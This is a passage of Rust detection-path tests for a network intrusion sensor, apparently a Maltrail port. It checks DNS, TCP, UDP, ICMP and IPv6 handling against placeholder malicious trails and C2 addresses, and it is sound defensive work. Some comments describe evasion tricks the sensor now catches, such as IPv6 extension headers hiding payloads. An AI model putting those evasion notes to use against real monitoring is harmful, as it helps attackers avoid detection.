//! Detection-path tests.
//!
//! Each test drives the real `process_packet` / `check_domain` code through the testkit
//! harness and asserts on the events actually written to a log file, so the assertions cover
//! the whole chain (parse -> detect -> format -> write) rather than an internal API.

use maltrail_sensor::testkit::*;

const MALWARE: (&str, &str) = ("malware (dummy)", "ref");

fn trails(entries: &[(&str, &str, &str)]) -> Harness {
    Harness::new(entries)
}

fn dns(name: &str) -> Vec<u8> {
    dns_query(name, 1, 1, 0x0100)
}

// --- _check_domain ---------------------------------------------------------------

#[test]
fn exact_domain_hit() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com"))), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail_type, "DNS");
    assert_eq!(events[0].trail, "evil.com");
    assert_eq!(events[0].info, "malware (dummy)");
    assert_eq!(events[0].proto, "UDP");
}

#[test]
fn a_compressed_question_name_is_still_checked() {
    // the QNAME is a pointer to the name, stored after QTYPE/QCLASS
    let mut m = vec![0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0, 0xc0, 18, 0, 1, 0, 1];
    m.extend_from_slice(b"\x04evil\x03com\x00");
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &m)), 1);
    assert_eq!(h.trails(), vec!["evil.com"]);
}

#[test]
fn subdomain_hit_marks_parent() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("www.evil.com"))), 1);
    assert_eq!(h.trails(), vec!["(www).evil.com"]);
}

#[test]
fn onion_via_tor2web_gateway() {
    let mut h = trails(&[("badsite.onion", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("badsite.onion.to"))), 1);
    assert_eq!(h.trails(), vec!["badsite.onion(.to)"]);
}

#[test]
fn ip_adress_com_relation() {
    let mut h = trails(&[("evil", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.ip-adress.com"))), 1);
    assert_eq!(h.trails(), vec!["evil(.ip-adress.com)"]);
}

#[test]
fn a_name_seen_before_a_reload_is_matched_after_it() {
    let mut h = trails(&[("other.com", MALWARE.0, MALWARE.1)]);
    let hello = maltrail_sensor::protocols::tls::build_client_hello("evil.com", true);
    let ask = |h: &mut Harness, at: u64| {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com"))), at);
        h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp(50400, 443, 0x18, &hello)), at + 1);
    };
    for i in 0..4 {
        ask(&mut h, 10 * i); // often enough to be remembered as clean
    }
    assert!(h.events().is_empty());
    h.reload(&[("evil.com", MALWARE.0, MALWARE.1)]);
    ask(&mut h, 100);
    assert_eq!(h.trails(), ["evil.com"; 2]);
}

#[test]
fn clean_domain_is_silent() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("good.com"))), 1);
    assert!(h.events().is_empty());
}

#[test]
fn wildcard_regex_trail() {
    let mut h = trails(&[("dga[0-9]+\\.wildcard-test\\.com", MALWARE.0, "(static)")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("dga4242.wildcard-test.com"))), 1);
    assert_eq!(h.trails(), vec!["dga4242.wildcard-test.com"]);
}

#[test]
fn wildcard_regex_trail_brackets_the_prefix() {
    let mut h = trails(&[("dga[0-9]+\\.wildcard-test\\.com", MALWARE.0, "(static)")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("x.dga1.wildcard-test.com"))), 1);
    // prefix is bracketed, then ".)" is rewritten to ")."
    assert_eq!(h.trails(), vec!["(x).dga1.wildcard-test.com"]);
}

#[test]
fn ip_literal_query_is_ignored() {
    let mut h = trails(&[("1.2.3.4", MALWARE.0, MALWARE.1)]);
    // a DNS query for a dotted-quad name must not be treated as a domain
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("1.2.3.4"))), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn infrastructure_names_under_suspicious_parents_are_skipped() {
    // e.g. ns2.nobel.su: an [rd]ns/nf/mx/nic name under a "suspicious" parent is not itself
    // an indicator, and the walk continues to the next parent
    let mut h = trails(&[("nobel.su", "sinkhole test (malware)", "(static)")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("ns2.nobel.su"))), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn dynamic_dns_parents_are_skipped_for_bare_and_www() {
    // NOTE: a ".example" name would be dropped by IGNORE_DNS_QUERY_SUFFIXES before it ever
    // reaches the domain check (see dns_queries_with_ignored_suffixes_are_dropped).
    let mut h = trails(&[("noip-dyn.com", "dynamic domain (suspicious)", "(static)")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("noip-dyn.com"))), 1);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40001, 53, &dns("www.noip-dyn.com"))), 2);
    assert!(h.events().is_empty(), "{:?}", h.events());
    // ... but a real subdomain still fires
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40002, 53, &dns("victim.noip-dyn.com"))), 3);
    assert_eq!(h.trails(), vec!["(victim).noip-dyn.com"]);
}

#[test]
fn dns_queries_with_ignored_suffixes_are_dropped() {
    // IGNORE_DNS_QUERY_SUFFIXES / the ".intranet." guard short-circuit the whole DNS path,
    // before any trail or heuristic check.
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1), ("corp", MALWARE.0, MALWARE.1)]);
    let quiet = ["qzxkvjwqpbdfgh.example", "evil.local", "1.0.0.127.in-addr.arpa", "x.intranet.corp", "files.corp"];
    for (i, name) in quiet.iter().enumerate() {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000 + i as u16, 53, &dns(name))), 1 + i as u64);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn an_own_trail_with_an_ignored_suffix_is_detected() {
    // A decoy, "backup.corp": saved without a complaint, found in HTTP and never in DNS.
    let mut h = trails(&[("backup.corp", MALWARE.0, MALWARE.1)]);
    for (i, name) in ["backup.corp", "www.backup.corp", "xbackup.corp", "files.corp"].iter().enumerate() {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000 + i as u16, 53, &dns(name))), 1 + i as u64);
    }
    assert_eq!(h.trails(), vec!["backup.corp", "(www).backup.corp"]);
}

#[test]
fn an_event_that_waits_is_written_when_the_clock_goes_back() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com"))), 100_000);
    maltrail_sensor::process::release_held(&mut h.state, 100_001, false);
    assert_eq!(h.state.shared.held.len(), 1, "the control: it still waits for its answer");
    maltrail_sensor::process::release_held(&mut h.state, 100_000 - 3600, false);
    assert!(h.state.shared.held.is_empty(), "held until the clock is there again");
}

#[test]
fn condensable_events_are_held_until_a_flush() {
    // CONDENSE_ON_INFO_KEYWORDS ("tor exit", "user agent", "port scanning", ...) buffer the
    // event until the condensing flush, exactly like core/log.py. ("attacker" is also a
    // condense keyword, but a SYN to an "attacker" trail is suppressed outright - see
    // attacker_and_off_web_parking_trails_are_suppressed_on_syn.)
    let mut h = trails(&[("66.66.66.66", "tor exit node", "ref")]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"")), 1);
    assert!(h.raw_events().is_empty(), "condensable events must not be written immediately");
    h.flush();
    assert_eq!(h.raw_events().len(), 1);
}

#[test]
fn condensing_merges_ports_and_destinations() {
    let mut h = trails(&[("66.66.66.66", "tor exit node", "ref")]);
    for i in 0..3u16 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000 + i, 443 + i, 0x02, b"")), 1 + i as u64);
    }
    let events = h.events();
    assert_eq!(events.len(), 1, "one condensed record per (src_ip, trail): {events:?}");
    assert_eq!(events[0].src_port, "50000,50001,50002");
    assert_eq!(events[0].dst_port, "443,444,445");
}

// --- TCP / UDP / ICMP ------------------------------------------------------------

#[test]
fn tcp_syn_to_bad_ip() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"")), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail_type, "IP");
    assert_eq!(events[0].trail, "66.66.66.66 (no answer)");
}

#[test]
fn tcp_syn_ipport_trail() {
    let mut h = trails(&[("66.66.66.66:4444", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 4444, 0x02, b"")), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail_type, "IPORT");
    assert_eq!(events[0].trail, "66.66.66.66:4444 (no answer)");
}

#[test]
fn ecn_setup_syn_matches_ip_trails() {
    // SYN+ECE+CWR (RFC 3168), and the same with AccECN's AE bit (the low bit of byte 12)
    let ecn = tcp(50000, 4444, 0xc2, b"");
    let mut acc_ecn = tcp(50001, 4444, 0xc2, b"");
    acc_ecn[12] |= 0x01;
    let mut h = trails(&[("66.66.66.66:4444", "c2 (dummy)", "ref"), ("dead::beef", "badnet (dummy)", "ref")]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &ecn), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &acc_ecn), 2);
    h.feed_ip(&ipv6(6, "dead::1", "dead::beef", &tcp(50000, 443, 0xc2, b"")), 3);
    // an ECE SYN-ACK is the server's answer, not a connection start
    h.feed_ip(&ipv4(6, "66.66.66.66", "10.0.0.5", &tcp(4444, 50002, 0x52, b"")), 4);
    let events = h.events();
    let got: Vec<(&str, &str)> = events.iter().map(|e| (e.trail_type.as_str(), e.trail.as_str())).collect();
    assert_eq!(
        got,
        vec![
            ("IPORT", "66.66.66.66:4444 (no answer)"),
            ("IPORT", "66.66.66.66:4444 (no answer)"),
            ("IP", "dead::beef (no answer)")
        ],
        "{events:?}"
    );
}

#[test]
fn attacker_and_off_web_parking_trails_are_suppressed_on_syn() {
    let mut h = trails(&[("66.66.66.66", "known attacker", "ref"), ("77.77.77.77", "parking site", "ref")]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"")), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "77.77.77.77", &tcp(50001, 8080, 0x02, b"")), 2);
    assert!(h.events().is_empty(), "{:?}", h.events());
    // a parking site on a web port is still reported
    h.feed_ip(&ipv4(6, "10.0.0.5", "77.77.77.77", &tcp(50002, 80, 0x02, b"")), 3);
    assert_eq!(h.trails(), vec!["77.77.77.77 (no answer)"]);
}

// --- did it connect: the outcome of an outbound hit, as a fact on its trail ---------------------------

#[test]
fn a_syn_to_a_listed_address_says_whether_it_connected() {
    let outcome = |answer: Option<u8>| {
        let mut h = trails(&[("66.66.66.66", MALWARE.0, MALWARE.1)]);
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"")), 1);
        if let Some(flags) = answer {
            h.feed_ip(&ipv4(6, "66.66.66.66", "10.0.0.5", &tcp(443, 50000, flags, b"")), 1);
        }
        h.trails()
    };
    assert_eq!(outcome(Some(0x12)), ["66.66.66.66 (connected)"]);
    assert_eq!(outcome(Some(0x14)), ["66.66.66.66 (refused)"]);
    assert_eq!(outcome(None), ["66.66.66.66 (no answer)"]);
}

/// The address is listed, the name the client asks it for tells what it is today. Written as soon as the
/// greeting is there, after two seconds without one, and never with a name that is no name.
#[test]
fn a_connection_to_a_listed_address_says_which_name_was_asked_for() {
    let hello = |sni: &str| maltrail_sensor::protocols::tls::build_client_hello(sni, true);
    let run = |first: &[u8], port: u16| {
        let mut h = trails(&[("66.66.66.66", MALWARE.0, MALWARE.1)]);
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, port, 0x02, b"")), 1);
        h.feed_ip(&ipv4(6, "66.66.66.66", "10.0.0.5", &tcp(port, 50000, 0x12, b"")), 1);
        assert!(h.raw_events().is_empty());
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, port, 0x18, first)), 1);
        maltrail_sensor::process::release_held(&mut h.state, 2, false);
        let at_once = h.raw_events().len();
        maltrail_sensor::process::release_held(&mut h.state, 3, false);
        (at_once, h.raw_events().into_iter().map(|e| e.trail).collect::<Vec<_>>())
    };
    let named = vec!["66.66.66.66 (connected, asked for pubsub.example.tv)".to_string()];
    assert_eq!(run(&hello("PubSub.example.tv"), 443), (1, named.clone()));
    assert_eq!(run(&hello("pubsub.example.tv"), 4444), (1, named));
    let plain = vec!["66.66.66.66 (connected)".to_string()];
    assert_eq!(run(b"SSH-2.0-x\r\n", 22), (0, plain.clone()));
    assert_eq!(run(&hello("a.b) (malware\""), 443).1, plain);
}

/// A response from 192.0.2.53 to 10.0.0.5:40000 for `name`, with `rcode` and A records `addrs`.
fn answer(name: &str, rcode: u8, addrs: &[[u8; 4]]) -> Vec<u8> {
    let mut dns = vec![0, 1, 0x81, 0x80 | rcode, 0, 1, 0, addrs.len() as u8, 0, 0, 0, 0];
    for label in name.split('.') {
        dns.push(label.len() as u8);
        dns.extend_from_slice(label.as_bytes());
    }
    dns.extend_from_slice(&[0, 0, 1, 0, 1]);
    for a in addrs {
        dns.extend_from_slice(&[0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4]);
        dns.extend_from_slice(a);
    }
    ipv4(17, "192.0.2.53", "10.0.0.5", &udp(53, 40000, &dns))
}

#[test]
fn a_lookup_of_a_listed_name_says_what_came_of_it() {
    let lookup = |rcode: u8, addrs: &[[u8; 4]], then: &[Vec<u8>]| {
        let mut h = trails(&[("evil-c2.com", MALWARE.0, MALWARE.1), ("6.6.6.6", "sinkhole shadowserver", "(static)")]);
        h.feed_ip(&ipv4(17, "10.0.0.5", "192.0.2.53", &udp(40000, 53, &dns_query("evil-c2.com", 1, 1, 0x0100))), 1);
        h.feed_ip(&answer("evil-c2.com", rcode, addrs), 1);
        for packet in then {
            h.feed_ip(packet, 2);
        }
        h.trails().into_iter().filter(|t| t.starts_with("evil-c2.com")).collect::<Vec<_>>()
    };
    let syn = ipv4(6, "10.0.0.5", "93.184.216.34", &tcp(50000, 443, 0x02, b""));
    let syn_ack = ipv4(6, "93.184.216.34", "10.0.0.5", &tcp(443, 50000, 0x12, b""));
    assert_eq!(lookup(3, &[], &[]), ["evil-c2.com (NXDOMAIN)"]);
    assert_eq!(
        lookup(0, &[[93, 184, 216, 34]], &[syn.clone(), syn_ack.clone()]),
        ["evil-c2.com (connected 93.184.216.34:443)"]
    );
    assert_eq!(
        lookup(0, &[[93, 184, 216, 34], [93, 184, 216, 35]], &[syn]),
        ["evil-c2.com (resolved 93.184.216.34 +1)"],
        "its SYN went by, but no answer from outside ever did"
    );
    assert_eq!(lookup(0, &[[6, 6, 6, 6]], &[]), ["evil-c2.com (sinkholed 6.6.6.6)"]);
    // A phone on Wi-Fi: its questions pass the mirror port, its connections never do. That none was seen says nothing
    assert_eq!(lookup(0, &[[93, 184, 216, 34]], &[]), ["evil-c2.com (resolved 93.184.216.34)"]);
    let inside = ipv4(6, "10.0.0.9", "10.0.0.5", &tcp(443, 50000, 0x12, b""));
    assert_eq!(lookup(0, &[[93, 184, 216, 34]], &[inside]), ["evil-c2.com (resolved 93.184.216.34)"]);
    // a reply from another address is not the C2 answering
    let other = ipv4(6, "93.184.216.99", "10.0.0.5", &tcp(443, 50000, 0x12, b""));
    assert_eq!(lookup(0, &[[93, 184, 216, 34]], &[other]), ["evil-c2.com (resolved 93.184.216.34, no connection)"]);
    // the empty AAAA half of a dual-stack lookup answers nothing: the A that follows does
    let mut h = trails(&[("evil-c2.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "192.0.2.53", &udp(40000, 53, &dns_query("evil-c2.com", 1, 1, 0x0100))), 1);
    h.feed_ip(&answer("evil-c2.com", 0, &[]), 1);
    h.feed_ip(&answer("evil-c2.com", 3, &[]), 1);
    assert_eq!(h.trails(), ["evil-c2.com (NXDOMAIN)"]);
}

#[test]
fn inbound_syn_from_bad_source_excludes_malware_infos() {
    let mut h = trails(&[("9.9.9.1", "malware (dummy)", "ref"), ("9.9.9.2", "botnet c2", "ref")]);
    h.feed_ip(&ipv4(6, "9.9.9.1", "10.0.0.5", &tcp(31337, 50000, 0x02, b"")), 1);
    assert!(h.events().is_empty(), "the src branch drops 'malware' infos: {:?}", h.events());
    h.feed_ip(&ipv4(6, "9.9.9.2", "10.0.0.5", &tcp(31338, 50001, 0x02, b"")), 2);
    assert_eq!(h.trails(), vec!["9.9.9.2"]);
}

#[test]
fn duplicate_syn_bursts_collapse() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    for _ in 0..5 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"")), 1);
    }
    assert_eq!(h.events().len(), 1, "identical SYNs in one second must collapse");
}

#[test]
fn answering_a_listed_host_that_asked_first_is_not_reaching_it() {
    // A BitTorrent node with its port forwarded answers DHT queries from anyone, botted routers included:
    // the answer goes TO a "bot mikrotik (malware)" address, but the bot started the exchange. Malware goes
    // out; the same datagram sent unprompted is reported.
    let listed = [("212.11.29.24", "bot mikrotik (malware)", "(static)"), ("45.83.64.1", "known attacker", "(static)")];
    let mut h = Harness::with_options(&listed, HarnessOptions::heuristics());
    for (k, bad) in ["212.11.29.24", "45.83.64.1"].iter().enumerate() {
        h.feed_ip(&ipv4(17, bad, "192.168.0.240", &udp(46895, 13081, &[0u8; 94])), 1 + k as u64);
        h.feed_ip(&ipv4(17, "192.168.0.240", bad, &udp(13081, 46895, &[0u8; 299])), 1 + k as u64);
    }
    let events = h.events();
    assert_eq!(events.len(), 1, "only the attacker's own datagram, never our answers: {events:?}");
    assert_eq!((events[0].src_ip.as_str(), events[0].info.as_str()), ("45.83.64.1", "known attacker"));

    let mut h = Harness::with_options(&listed, HarnessOptions::heuristics());
    h.feed_ip(&ipv4(17, "192.168.0.240", "212.11.29.24", &udp(13081, 46895, &[0u8; 299])), 1);
    assert_eq!(h.trails(), vec!["212.11.29.24"], "unprompted, it is our host reaching a listed one");
}

#[test]
fn udp_non_dns_to_bad_ip() {
    let mut h = trails(&[("66.66.66.66", "suspicious (dummy)", "ref")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "66.66.66.66", &udp(40000, 1900, &[0u8; 8])), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail, "66.66.66.66");
    assert_eq!(events[0].proto, "UDP");
}

#[test]
fn a_query_with_an_underscore_reaches_the_lookup() {
    // VALID_DNS_NAME_REGEX rejected '_' outright, so the query was thrown away BEFORE the trail
    // lookup. 134 static trails - dynamic-DNS hosts, mostly - could therefore never fire, however
    // exactly they matched. The underscore is legal in a queried name (SRV, _dmarc, DKIM) and
    // sensor/tools/check_trails.py reported the strandings.
    let mut h = trails(&[("dheeraj_gaurav.mooo.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("dheeraj_gaurav.mooo.com"))), 1);
    assert_eq!(h.trails(), vec!["dheeraj_gaurav.mooo.com"], "an underscore name must reach the lookup");
}

#[test]
fn an_underscore_in_the_last_label_is_still_rejected() {
    // The positive control for the widening: the trailing label is a TLD and no real one has an
    // underscore, so it stays out of the last position.
    let mut h = trails(&[("evil.tld_x", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.tld_x"))), 1);
    assert!(h.events().is_empty(), "an underscore in the TLD position must still be rejected");
}

#[test]
fn udp_non_dns_to_malware_ip_is_reported() {
    // Non-DNS UDP follows the TCP rule: "attacker" is suppressed on the dst side and "malware"
    // only on the src side. Collapsing both matches into one `trail` and applying the src-side
    // "malware" suppression to it would make a datagram TO a known C2 address produce nothing.
    let mut h = trails(&[("66.66.66.66", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "66.66.66.66", &udp(40000, 4444, &[0u8; 8])), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "UDP to a malware-listed destination must be reported: {events:?}");
    assert_eq!(events[0].trail, "66.66.66.66");
    assert_eq!(events[0].proto, "UDP");
}

#[test]
fn a_udp_c2_that_answers_is_still_reported_the_next_time() {
    let mut h = trails(&[("6.6.6.6", MALWARE.0, MALWARE.1)]);
    for (hour, sport) in [(0u64, 40000), (1, 40000), (2, 41000)] {
        let sec = 1_700_000_000 + hour * 3600;
        h.feed_ip(&ipv4(17, "10.0.0.5", "6.6.6.6", &udp(sport, 7777, b"beacon")), sec);
        h.feed_ip(&ipv4(17, "6.6.6.6", "10.0.0.5", &udp(7777, sport, b"answer")), sec + 1);
    }
    assert_eq!(h.trails(), vec!["6.6.6.6"; 3], "an answer once made every later beacon 'a reply'");

    // the peer spoke first (a DHT query): our answers are its exchange, however many
    let mut h = trails(&[("6.6.6.6", MALWARE.0, MALWARE.1)]);
    for sec in [1_700_000_000u64, 1_700_003_600] {
        h.feed_ip(&ipv4(17, "6.6.6.6", "10.0.0.5", &udp(7777, 6881, b"query")), sec);
        h.feed_ip(&ipv4(17, "10.0.0.5", "6.6.6.6", &udp(6881, 7777, b"answer")), sec + 1);
    }
    assert!(h.events().is_empty());
}

#[test]
fn an_ip_port_trail_matches_udp_too() {
    let mut h = trails(&[("6.6.6.6:7777", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "6.6.6.6", &udp(40000, 7778, b"x")), 1);
    assert!(h.events().is_empty(), "another port is another service");
    h.feed_ip(&ipv4(17, "10.0.0.5", "6.6.6.6", &udp(40000, 7777, b"x")), 2);
    let events = h.events();
    assert_eq!((events.len(), events[0].trail_type.as_str(), events[0].trail.as_str()), (1, "IPORT", "6.6.6.6:7777"));
}

#[test]
fn a_subdomain_flood_does_not_hide_a_listed_name_of_the_zone() {
    for heuristics in [false, true] {
        let options = if heuristics { HarnessOptions::heuristics() } else { HarnessOptions::quiet() };
        let mut h = Harness::with_options(&[("listed.ddns-zone.org", MALWARE.0, MALWARE.1)], options);
        for i in 0..1100 {
            h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns(&format!("r{i}.ddns-zone.org")))), 1);
        }
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("listed.ddns-zone.org"))), 2);
        assert!(h.trails().iter().any(|t| t == "listed.ddns-zone.org"), "heuristics {heuristics}");
    }
}

#[test]
fn udp_non_dns_from_malware_ip_stays_suppressed() {
    // The positive control for the test above: the src-side "malware" rule is the one that was
    // intended, and it still holds. Backscatter from a listed host is not a detection.
    let mut h = trails(&[("66.66.66.66", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "66.66.66.66", "10.0.0.5", &udp(4444, 40000, &[0u8; 8])), 1);
    assert!(h.events().is_empty(), "UDP FROM a malware-listed source stays suppressed");
}

#[test]
fn udp_non_dns_to_attacker_ip_is_suppressed() {
    // The dst-side rule the TCP path uses, now applied here too.
    let mut h = trails(&[("66.66.66.66", "attacker (dummy)", "ref")]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "66.66.66.66", &udp(40000, 4444, &[0u8; 8])), 1);
    assert!(h.events().is_empty(), "UDP to an attacker-listed destination stays suppressed");
}

#[test]
fn distinct_dns_queries_on_one_socket_are_both_examined() {
    // The burst filter runs BEFORE the DNS parser. Keyed on (second, 5-tuple) alone, a clean query
    // immediately followed by a malicious one on the same resolver socket in the same second would
    // never be parsed; a payload hash in the key prevents that. A stub resolver walking its
    // `search` list does exactly this.
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("good.example"))), 1);
    h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com"))), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "the second query on a reused socket must still be examined: {events:?}");
    assert_eq!(events[0].trail, "evil.com");
}

#[test]
fn identical_dns_datagrams_still_collapse() {
    // The positive control for the test above: burst suppression is still doing its job. A
    // byte-for-byte repeat (a retransmit) is skipped, which is all the filter was ever for.
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    let packet = ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com")));
    h.feed_ip(&packet, 1);
    h.feed_ip(&packet, 1);
    assert_eq!(h.events().len(), 1, "identical datagrams in one second must still collapse");
}

#[test]
fn icmp_echo_request_only() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    let echo = [0x08u8, 0x00, 0, 0, 0, 0, 0, 0];
    h.feed_ip(&ipv4(1, "10.0.0.5", "66.66.66.66", &echo), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].proto, "ICMP");
    assert_eq!(events[0].src_port, "-");
    assert_eq!(events[0].dst_port, "-");
    assert_eq!(events[0].trail, "66.66.66.66");

    let reply = [0x00u8, 0x00, 0, 0, 0, 0, 0, 0];
    h.feed_ip(&ipv4(1, "10.0.0.5", "66.66.66.66", &reply), 2);
    assert_eq!(h.events().len(), 1, "echo replies must be ignored");
}

#[test]
fn ipv4_options_shift_the_transport_header() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    let packet = ipv4_opts(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b""), 6, 0);
    h.feed_ip(&packet, 1);
    assert_eq!(h.trails(), vec!["66.66.66.66 (no answer)"]);
}

#[test]
fn non_first_fragment_is_skipped() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    let packet = ipv4_opts(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b""), 5, 0x0001);
    h.feed_ip(&packet, 1);
    assert!(h.events().is_empty());
    assert!(h.errors().is_empty(), "fragment handling must not log an error");
}

#[test]
fn non_ip_offsets_are_dropped_quietly() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    h.feed_ip(&[0u8; 64], 1);
    h.feed_ip(&[0x30u8; 64], 1);
    assert!(h.events().is_empty());
    assert!(h.errors().is_empty());
}

#[test]
fn ipv6_detections() {
    let mut h = trails(&[("dead::beef", "badnet (dummy)", "ref"), ("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv6(6, "dead::1", "dead::beef", &tcp(50000, 443, 0x02, b"")), 1);
    assert_eq!(h.trails(), vec!["dead::beef (no answer)"]);
    h.feed_ip(&ipv6(17, "dead::1", "dead::2", &udp(40000, 53, &dns("evil.com"))), 2);
    assert_eq!(h.trails(), vec!["dead::beef (no answer)", "evil.com"]);
}

#[test]
fn ipv6_extension_headers_do_not_hide_the_payload() {
    // An IPv6 packet may carry Hop-by-Hop, Routing or Destination-Options headers between the
    // fixed header and the transport header. Until the chain was walked, Next Header was taken as
    // the protocol, so such a packet reported protocol 0/43/60 - the transport header was never
    // located and NO port, DNS name, HTTP host or TLS SNI was ever read from it. One 8-byte
    // Hop-by-Hop header was enough to hide a packet from every payload-derived trail, which is a
    // detection-evasion primitive rather than a coverage gap.
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);

    h.feed_ip(&ipv6_ext(17, "dead::1", "dead::2", &[(0, 6)], &udp(40000, 53, &dns("evil.com"))), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "a Hop-by-Hop header must not hide the DNS query behind it");

    // a chain, and one of the 4-octet-unit kinds (AH) which measures its length differently
    h.feed_ip(&ipv6_ext(17, "dead::3", "dead::4", &[(0, 6), (60, 6), (43, 14)], &udp(40001, 53, &dns("evil.com"))), 2);
    assert!(h.errors().is_empty(), "{:?}", h.errors());
}

#[test]
fn ipv6_port_trails_survive_an_extension_header() {
    // the same evasion, seen from the trail type: with the transport header unreachable there is
    // no port, so an IP:port trail silently degrades to a plain IP match or to nothing at all
    let mut h = trails(&[("[dead::beef]:443", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv6_ext(6, "dead::1", "dead::beef", &[(60, 6)], &tcp(50000, 443, 0x02, b"")), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail, "[dead::beef]:443 (no answer)");
}

#[test]
fn tunnelled_traffic_is_not_invisible() {
    // A SPAN feed at a datacentre or corporate border is usually an OVERLAY: the packets on the
